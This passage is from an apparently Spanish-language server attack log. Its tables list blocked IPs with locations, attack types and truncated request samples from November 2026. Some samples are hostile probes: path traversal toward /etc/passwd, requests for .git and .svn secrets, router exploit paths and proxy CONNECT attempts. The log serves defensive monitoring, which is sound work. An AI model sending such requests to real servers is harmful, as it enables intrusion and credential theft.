| 86 | United Kingdom (Leeds) | `87.236.176.130` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:18:10` | 1 | `*1` | Bloqueado (`DROP` + `444`) |
| 87 | United Kingdom (Leeds) | `87.236.176.112` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:17:40` | 1 | `\x00\x00\x00\x09\x00\x03\x00\x00\x00` | Bloqueado (`DROP` + `444`) |
| 88 | United Kingdom (Manchester) | `185.247.137.124` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:17:10` | 1 | `\x00\x0E8\x9D N^-I9\xE4\x00\x00\x00\x00\x00` | Bloqueado (`DROP` + `444`) |
| 89 | United Kingdom (Leeds) | `87.236.176.134` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:16:53` | 1 | `OPTIONS sip:5.40.23.121 SIP/2.0` | Bloqueado (`DROP` + `444`) |
| 90 | United Kingdom (Leeds) | `195.96.139.141` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:16:33` | 1 | `OPTIONS * RTSP/1.0` | Bloqueado (`DROP` + `444`) |
| 91 | United Kingdom (Leeds) | `87.236.176.113` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-22 12:16:18` | 1 | `\x03\x00\x00,'\xE0\x00\x00\x00\x00\x00Cookie:...` | Bloqueado (`DROP` + `444`) |
| 92 | United Kingdom (Manchester) | `185.247.137.114` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:16:03` | 1 | `\x80\x00\x00(\x01i1\xA2\x00\x00\x00\x00\x00\x...` | Bloqueado (`DROP` + `444`) |
| 93 | United Kingdom (Leeds) | `87.236.176.129` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 12:15:32` | 1 | `\x05\x00\x0B\x03\x10\x00\x00\x00H\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 94 | United Kingdom (Leeds) | `195.96.139.113` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 12:15:02` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 95 | United States (Pleasanton) | `65.49.1.132` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 11:47:54` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 96 | United States (Cazadero) | `216.218.206.67` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 11:37:58` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 97 | United States (Phoenix) | `20.172.68.78` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 11:30:13` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 98 | United States (San Diego) | `66.240.192.82` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 11:27:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 99 | Hong Kong (Hong Kong) | `152.32.169.42` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 10:40:51` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 100 | Hong Kong (Chai Wan) | `156.225.1.65` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 10:40:50` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 101 | United States (North Bergen) | `159.223.156.26` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 09:02:40` | 1 | `\x00\x0E8\x01\x01\x01\x01\x01\x01\x01\x01\x00...` | Bloqueado (`DROP` + `444`) |
| 102 | United States (Des Moines) | `13.86.107.131` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 08:39:55` | 1 | `POST /mcp HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 103 | United States (Denver) | `70.39.116.195` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 08:33:18` | 1 | `GET http://probe.invalid/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 104 | Singapore (Singapore) | `152.42.241.142` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-22 08:18:28` | 1 | `CONNECT google.com:443 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 105 | United States (San Antonio) | `40.74.210.14` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 08:14:13` | 1 | `GET /autodiscover/autodiscover.json?@zdi/Powe...` | Bloqueado (`DROP` + `444`) |
| 106 | United States (Boydton) | `20.51.246.186` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 08:09:18` | 1 | `MGLNDD_5.40.23.121_80` | Bloqueado (`DROP` + `444`) |
| 107 | United States (Cedar Knolls) | `172.104.11.4` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 07:23:06` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 108 | United States (Dallas) | `109.105.210.104` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 07:14:35` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 109 | Brazil (União da Vitória) | `177.222.217.35` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 07:09:02` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 110 | South Africa (Pretoria) | `105.186.125.227` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 06:58:30` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 111 | United States (Santa Clara) | `205.210.31.59` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 06:33:08` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 112 | The Netherlands (Amsterdam) | `45.156.128.41` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 06:17:28` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 113 | United States (Chicago) | `172.234.217.129` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:55:48` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 114 | United Kingdom (Leeds) | `195.96.139.69` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:45:53` | 1 | `\x16\x03\x01\x01` | Bloqueado (`DROP` + `444`) |
| 115 | United Kingdom (Manchester) | `185.247.137.55` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:45:40` | 1 | `\x15\x7Fe\x00\x0E\x00/00IDED` | Bloqueado (`DROP` + `444`) |
| 116 | United Kingdom (Leeds) | `87.236.176.72` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:45:25` | 1 | `\xFB\x01` | Bloqueado (`DROP` + `444`) |
| 117 | United Kingdom (Leeds) | `195.96.139.45` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:44:54` | 1 | `HELFD\x00\x00\x00\x00\x00\x00\x00\xFF\xFF\xFF...` | Bloqueado (`DROP` + `444`) |
| 118 | United Kingdom (Leeds) | `87.236.176.42` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:44:09` | 1 | `stats` | Bloqueado (`DROP` + `444`) |
| 119 | United Kingdom (Leeds) | `87.236.176.66` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:43:39` | 1 | `\x01\x00\x00\x00\x00\xCD\x00\x01\x00\x00ANY-S...` | Bloqueado (`DROP` + `444`) |
| 120 | United Kingdom (Manchester) | `185.247.137.47` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:43:24` | 1 | `\x002\xD0\x01\x00\x01\x00,\x10A\x00\x04\x11^\...` | Bloqueado (`DROP` + `444`) |
| 121 | United Kingdom (Leeds) | `87.236.176.58` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:43:09` | 1 | `C\x87\x00\x00\x00\x00\x00\x8C\x00\x02=\x00\x0...` | Bloqueado (`DROP` + `444`) |
| 122 | United Kingdom (Manchester) | `185.247.137.40` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:42:08` | 1 | `\x00x\x00\x00\x01\x00\x00\x00\x01@\x01,\x00\x...` | Bloqueado (`DROP` + `444`) |
| 123 | United Kingdom (Leeds) | `195.96.139.56` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-22 05:41:53` | 1 | `$>\x00\x00\x00\x05\x01+\x0E\x01\x00` | Bloqueado (`DROP` + `444`) |
| 124 | United Kingdom (Leeds) | `87.236.176.52` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:41:38` | 1 | `<?xml version='1.0'?><stream:stream version='...` | Bloqueado (`DROP` + `444`) |
| 125 | United Kingdom (Leeds) | `87.236.176.71` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:41:08` | 1 | `\x01\x00\x00\x00\x01` | Bloqueado (`DROP` + `444`) |
| 126 | United Kingdom (Leeds) | `195.96.139.54` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-22 05:40:53` | 1 | `7\x00\x00\x00\x7F\x7F\x9Ex\x00\x00\x00\x00\xD...` | Bloqueado (`DROP` + `444`) |
| 127 | United Kingdom (Leeds) | `87.236.176.48` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:40:38` | 1 | `\x12\x01\x00\x1A\x00\x00\x00\x00\x00\x00\x0B\...` | Bloqueado (`DROP` + `444`) |
| 128 | United Kingdom (Leeds) | `87.236.176.61` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:40:07` | 1 | `\x10\x12\x00\x04MQTT\x05\x02\x00<\x05\x11\x00...` | Bloqueado (`DROP` + `444`) |
| 129 | United Kingdom (Leeds) | `87.236.176.46` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:39:52` | 1 | `*1` | Bloqueado (`DROP` + `444`) |
| 130 | United Kingdom (Leeds) | `87.236.176.73` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:39:07` | 1 | `\x00\x9C\x00\x01\x1A+<M\x00\x01\x00\x00\x01\x...` | Bloqueado (`DROP` + `444`) |
| 131 | United Kingdom (Manchester) | `185.247.137.71` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:38:36` | 1 | `OPTIONS sip:5.40.23.121 SIP/2.0` | Bloqueado (`DROP` + `444`) |
| 132 | United Kingdom (Leeds) | `87.236.176.53` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:38:15` | 1 | `OPTIONS * RTSP/1.0` | Bloqueado (`DROP` + `444`) |
| 133 | United Kingdom (Manchester) | `185.247.137.57` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-22 05:38:00` | 1 | `\x03\x00\x00,'\xE0\x00\x00\x00\x00\x00Cookie:...` | Bloqueado (`DROP` + `444`) |
| 134 | United Kingdom (Leeds) | `195.96.139.47` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:37:45` | 1 | `\x80\x00\x00(\xAC7\xB3\xA5\x00\x00\x00\x00\x0...` | Bloqueado (`DROP` + `444`) |
| 135 | United Kingdom (Leeds) | `87.236.176.69` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 05:37:14` | 1 | `\x05\x00\x0B\x03\x10\x00\x00\x00H\x00\x00\x00...` | Bloqueado (`DROP` + `444`) |
| 136 | United Kingdom (Leeds) | `195.96.139.44` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:36:44` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 137 | Hong Kong (Hong Kong) | `152.32.226.203` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 05:36:35` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 138 | United States (San Antonio) | `40.124.185.216` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 04:39:39` | 1 | `GET /hudson HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 139 | United Kingdom (London) | `213.166.84.36` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 04:33:16` | 1 | `<?xml version='1.0'?><stream:stream to='scan....` | Bloqueado (`DROP` + `444`) |
| 140 | United Kingdom (City of London) | `5.226.140.11` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 04:33:16` | 1 | `<?xml version='1.0'?><stream:stream to='scan....` | Bloqueado (`DROP` + `444`) |
| 141 | United Kingdom (City of London) | `195.206.182.196` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 04:33:16` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 142 | United Kingdom (City of London) | `5.226.140.26` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 04:33:16` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 143 | United Kingdom (City of London) | `217.146.80.100` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 04:33:16` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 144 | United Kingdom (City of London) | `193.32.209.235` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 04:17:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 145 | United Kingdom (City of London) | `185.216.145.172` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 04:17:57` | 1 | `\x00\x0E8\xEA\xCB3R\x01\xC3D` | Bloqueado (`DROP` + `444`) |
| 146 | United Kingdom (City of London) | `188.240.59.19` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 04:17:57` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 147 | United Kingdom (City of London) | `5.226.140.54` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 04:17:57` | 1 | `\x16\x03\x01\x02\x9F\x01\x00\x02\x9B\x03\x03l...` | Bloqueado (`DROP` + `444`) |
| 148 | United Kingdom (City of London) | `193.176.29.7` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-22 04:17:57` | 1 | `\x16\x03\x01\x02\x90\x01\x00\x02\x8C\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 149 | United Kingdom (London) | `200.138.46.16` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 04:17:28` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 150 | United States (Cedar Knolls) | `45.79.181.94` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 04:11:07` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 151 | United States (San Antonio) | `20.65.169.214` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 04:11:05` | 1 | `GET /manager/text/list HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 152 | United States (Des Moines) | `20.29.58.11` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-22 04:01:44` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 153 | Sweden (Stockholm) | `13.51.103.193` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 03:16:10` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 154 | Brazil (São Paulo) | `20.201.77.247` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-22 02:43:55` | 1 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 155 | Mozambique (Maputo) | `197.158.57.66` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 02:36:49` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 156 | Spain (Madrid) | `2.27.234.93` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 01:34:32` | 1 | `POST /cgi-bin/api.cgi?cmd=Login&token=null HT...` | Bloqueado (`DROP` + `444`) |
| 157 | Brazil (Itabira) | `177.53.58.215` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 01:28:23` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 158 | India (Bengaluru) | `117.251.157.227` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-22 01:17:14` | 1 | `GET /boaform/adminformLogout//boaform/admin/l...` | Bloqueado (`DROP` + `444`) |
| 159 | South Korea (Seoul) | `64.110.80.170` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-22 01:03:58` | 1 | `CONNECT ip.ifconfig.dpdns.org:443 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 160 | Vietnam (Hanoi) | `103.130.215.120` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-22 00:58:34` | 1 | `GET http://azenv.net/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 161 | Germany (Berlin) | `194.187.176.3` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-22 00:00:49` | 1 | `GET /rest/applinks/1.0/manifest HTTP/1.1` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-21 (104 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | France (Massy) | `216.180.246.55` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 04:21:24` | 20 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 2 | United States (Ann Arbor) | `66.132.195.113` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 17:05:13` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 3 | United Kingdom (London) | `35.203.210.36` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 13:23:26` | 6 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 4 | United States (Clifton) | `45.55.174.245` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 10:54:39` | 6 | `\x16\x03\x01\x05\xDE\x01\x00\x05\xDA\x03\x03P...` | Bloqueado (`DROP` + `444`) |
| 5 | United Kingdom (London) | `35.203.211.150` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 10:51:54` | 6 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 6 | Germany (Aachen) | `213.209.159.175` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 07:02:01` | 6 | `GET /site.zip HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | Germany (Frankfurt am Main) | `167.94.146.48` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 04:47:39` | 6 | `\x16\x03\x01\x05\xBA\x01\x00\x05\xB6\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 8 | United States (Los Angeles) | `165.154.182.182` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-21 07:20:09` | 5 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 9 | United States (Ann Arbor) | `66.132.195.119` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 06:09:31` | 5 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 10 | United States (Chicago) | `185.180.141.2` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 19:29:09` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 11 | The Netherlands (Amsterdam) | `45.156.128.69` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 18:49:51` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 12 | Germany (Frankfurt am Main) | `167.94.146.63` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 14:00:15` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 13 | Belgium (Brussels) | `35.206.155.5` | Inyección Protocolo Binario (RDP / SMB NTLM / MongoDB) | `2026-11-21 06:26:14` | 4 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 14 | India (Bengaluru) | `64.227.146.243` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 01:58:17` | 4 | `GET /aaa9 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 15 | Japan (Tokyo) | `47.74.4.118` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 19:39:55` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 16 | China (Beijing) | `49.232.4.60` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 18:05:48` | 3 | `POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/....` | Bloqueado (`DROP` + `444`) |
| 17 | Singapore (Singapore) | `47.84.205.209` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 12:28:29` | 3 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 18 | India (Bengaluru) | `64.227.146.163` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 23:57:58` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 19 | United States (Santa Clara) | `205.210.31.219` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 23:06:13` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 20 | Puerto Rico (San Juan) | `45.13.212.209` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 19:33:34` | 2 | `GET /rpc/soap-axis/confluenceservice-v2?wsdl ...` | Bloqueado (`DROP` + `444`) |
| 21 | United States (Chicago) | `185.180.141.5` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 19:28:57` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 22 | The Netherlands (Amsterdam) | `45.156.128.66` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 18:50:07` | 2 | `\x16\x03\x01\x00\xD2\x01\x00\x00\xCE\x03\x03)...` | Bloqueado (`DROP` + `444`) |
| 23 | Germany (Frankfurt am Main) | `47.254.146.168` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 18:48:41` | 2 | `\x16\x03\x01\x00\xEE\x01\x00\x00\xEA\x03\x03I...` | Bloqueado (`DROP` + `444`) |
| 24 | The Netherlands (Eygelshoven) | `45.74.28.182` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 18:10:19` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 25 | The Netherlands (Amsterdam) | `138.226.239.31` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 16:39:29` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 26 | United States (San Antonio) | `40.124.116.13` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 13:09:58` | 2 | `SSH-2.0-Go` | Bloqueado (`DROP` + `444`) |
| 27 | The Netherlands (Eygelshoven) | `45.74.28.205` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 10:01:57` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 28 | The Netherlands (Amsterdam) | `91.92.47.5` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-21 09:19:04` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 29 | United States (Hillsboro) | `5.78.119.228` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 09:13:47` | 2 | `POST /cgi-bin/luci/;stok=/locale HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 30 | The Netherlands (Amsterdam) | `2.57.122.189` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-21 08:24:45` | 2 | `GET /.git/HEAD HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 31 | Andorra (Andorra la Vella) | `193.47.62.108` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-21 08:22:46` | 2 | `GET /.svn/wc.db HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 32 | United States (Los Angeles) | `172.236.228.111` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 07:59:37` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 33 | South Korea (Seocho-gu) | `1.234.5.148` | Robo de Secretos / Repositorios (.env, .git, .kube) | `2026-11-21 07:04:20` | 2 | `GET /.git/config HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 34 | United States (Cedar Knolls) | `45.79.172.21` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 06:03:17` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 35 | United States (Cedar Knolls) | `45.79.181.223` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-21 05:12:05` | 2 | `\x16\x03\x01\x01` | Bloqueado (`DROP` + `444`) |
| 36 | China (Suzhou) | `58.240.112.150` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-21 04:49:40` | 2 | `CONNECT www.baidu.com:443 HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 37 | The Netherlands (Amsterdam) | `157.245.69.32` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 03:52:24` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 38 | The Netherlands (Eygelshoven) | `45.74.28.167` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 01:18:26` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 39 | United States (Ashburn) | `18.235.22.36` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 00:16:33` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 40 | United States (Ashburn) | `3.230.90.224` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 00:16:33` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 41 | The Netherlands (Amsterdam) | `45.156.87.44` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 00:01:45` | 2 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 42 | Australia (Sydney) | `54.253.208.103` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 23:10:14` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 43 | Switzerland (Zurich) | `185.191.236.38` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 23:09:52` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 44 | United States (San Antonio) | `40.124.187.34` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 22:57:33` | 1 | `GET /version HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 45 | United States (San Antonio) | `40.119.45.117` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-21 22:37:54` | 1 | `GET /ReportServer HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 46 | Germany (Frankfurt am Main) | `195.182.16.183` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 22:19:08` | 1 | `GET /..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpass...` | Bloqueado (`DROP` + `444`) |
| 47 | South Korea (Chilgok-gun) | `119.202.174.157` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-21 22:17:40` | 1 | `GET / HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 48 | United States (San Antonio) | `40.74.210.62` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-21 20:41:10` | 1 | `GET /actuator/health HTTP/1.1` | Bloqueado (`DROP` + `444`) |
